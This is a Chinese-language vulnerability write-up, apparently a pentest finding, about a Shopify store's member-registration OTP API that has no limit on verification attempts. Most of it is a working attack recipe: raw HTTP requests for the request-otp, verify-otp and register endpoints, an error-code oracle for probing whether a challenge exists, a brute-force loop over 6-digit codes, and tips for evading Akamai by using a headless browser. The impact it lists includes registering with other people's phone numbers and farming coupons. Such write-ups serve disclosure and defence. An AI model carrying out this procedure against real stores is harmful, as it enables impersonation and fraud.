# Shopify 站会员注册 verify-otp 无尝试次数限制 → 6 位 OTP 在线穷举

## 结论
`/tools/promoproxy/api/public/verify-otp` 在同一 OTP 挑战有效期内，对错误验证码**不做计数、不锁定、不限速**；
OTP 为 6 位数字（前端校验长度 6）。穷举 10^6 空间后可通过 `register` 以任意 `(email, phone)` 建号并自动登录。
同一接口 2001/2003 错误码可作「某 (email,phone) 是否已有有效挑战」的存在性 oracle。

## 接口三件套
| 方法 | 路径 | 作用 |
|---|---|---|
| POST | /tools/promoproxy/api/public/request-otp | 为 (phone,email) 建 OTP 挑战，无 captcha |
| POST | /tools/promoproxy/api/public/verify-otp | 校验 6 位码；无尝试上限 |
| POST | /tools/promoproxy/api/public/register | 用已校验的 (email,phone) 建号并登录 |

## 前置条件
1. **必须真实浏览器上下文**：Playwright/Puppeteer Chromium 打开 `https://<host>/account/register` 取得 Shopify 会话
   cookie（`_shopify_essential` / `_shopify_cmp`），再在页面内 `fetch` 同源调接口。
   把同一 cookie 抠出来用 curl 重放会被 Akamai 403（`errors.edgesuite.net`）——这是本链路最容易卡住的一点。
2. 先 `request-otp` 建挑战；同一手机号 60 秒限一次。
3. email 需能过后端 SMTP 可达性校验（实测 mailinator.com 域可通过）。
4. 节流约 2s/次；6 位空间全跑约 24 天，实战优先低熵候选（000000/123456/生日/号段尾数）。

## 复现步骤

### 1) 建立挑战
```
POST /tools/promoproxy/api/public/request-otp HTTP/2
Host: <host>
Content-Type: application/json
Cookie: _shopify_essential=...; _shopify_cmp=...

{"phone":"61234567","email":"probe@mailinator.com"}
```
期望：`HTTP 201 {}`

### 2) 探测挑战有效性（oracle，不消耗挑战）
```
POST /tools/promoproxy/api/public/verify-otp HTTP/2
Host: <host>
Content-Type: application/json
Cookie: _shopify_essential=...

{"phone":"61234567","email":"probe@mailinator.com","verification_code":"100001"}
```
- `HTTP 409 {"errorCode":2003,"error":"Verification code does not match"}` → 挑战存在，可继续猜
- `HTTP 404 {"errorCode":2001,...}` → 无有效挑战（未建/过期/已消费），需重新 request-otp

### 3) 穷举（核心判据）
循环发送 `verification_code=100002..1000NN`（间隔约 2s）：

```
20/20 → HTTP 409 {"errorCode":2003,...}
```
连续 20 次不同错误码全部 2003，无 429、无锁定、挑战未失效（第 20 次仍是 2003 而非 2001）
⇒ **无尝试次数限制成立**，可线性消耗 6 位空间。

响应不再是 2003（200/201）即为命中码；挑战可能一次消费，命中后立即进入第 4 步。

### 4) 建号并登录
```
POST /tools/promoproxy/api/public/register HTTP/2
Host: <host>
Content-Type: application/json

{"title":"Mr","first_name":"Test","last_name":"Probe",
 "email":"probe@mailinator.com","phone":"61234567",
 "password":"Abcd1234x","birthday":"","accepts_marketing":"false",
 "tags":["lang:|zh-HK|"]}
```
- 200/201 → 建号成功（自动登录）
- `HTTP 404 {"errorCode":3001,"error":"Email address and phone number are not matched or do not exist"}`
  → verify-otp 未通过，此接口正是它的下游门

## 判定速查
| 现象 | 含义 |
|---|---|
| request-otp 201 | 挑战已建 |
| verify-otp 409 / 2003 | 挑战在，码错（可继续） |
| verify-otp 404 / 2001 | 挑战不存在 |
| verify-otp 200/201 | 命中 |
| register 404 / 3001 | 未验证，建号被拒 |
| Akamai 403 errors.edgesuite.net | 非浏览器上下文/指纹被拒 |

## 失败常见原因
- **curl 重放 cookie → Akamai 403**：必须浏览器内同源 fetch。
- 2001：挑战未建或已过期，重新 request-otp（同号 60s 频控）。
- request-otp 4xx：邮箱域 SMTP 不可达 / 手机号格式不符。
- 2003 恒定但 register 仍 3001：验证态绑浏览器会话，register 要在同一页面上下文继续发。
- 目标若已加 WAF/风控（429、挑战改写、码位数变更），本结论不适用，需重新测。

## 影响
- 以任意 `(email, phone)` 注册并登录会员账号（冒用他人手机号/邮箱注册）；
- 2001/2003 差分可做账号/挑战存在性探测；
- 结合活动/优惠券/积分类业务可批量薅号。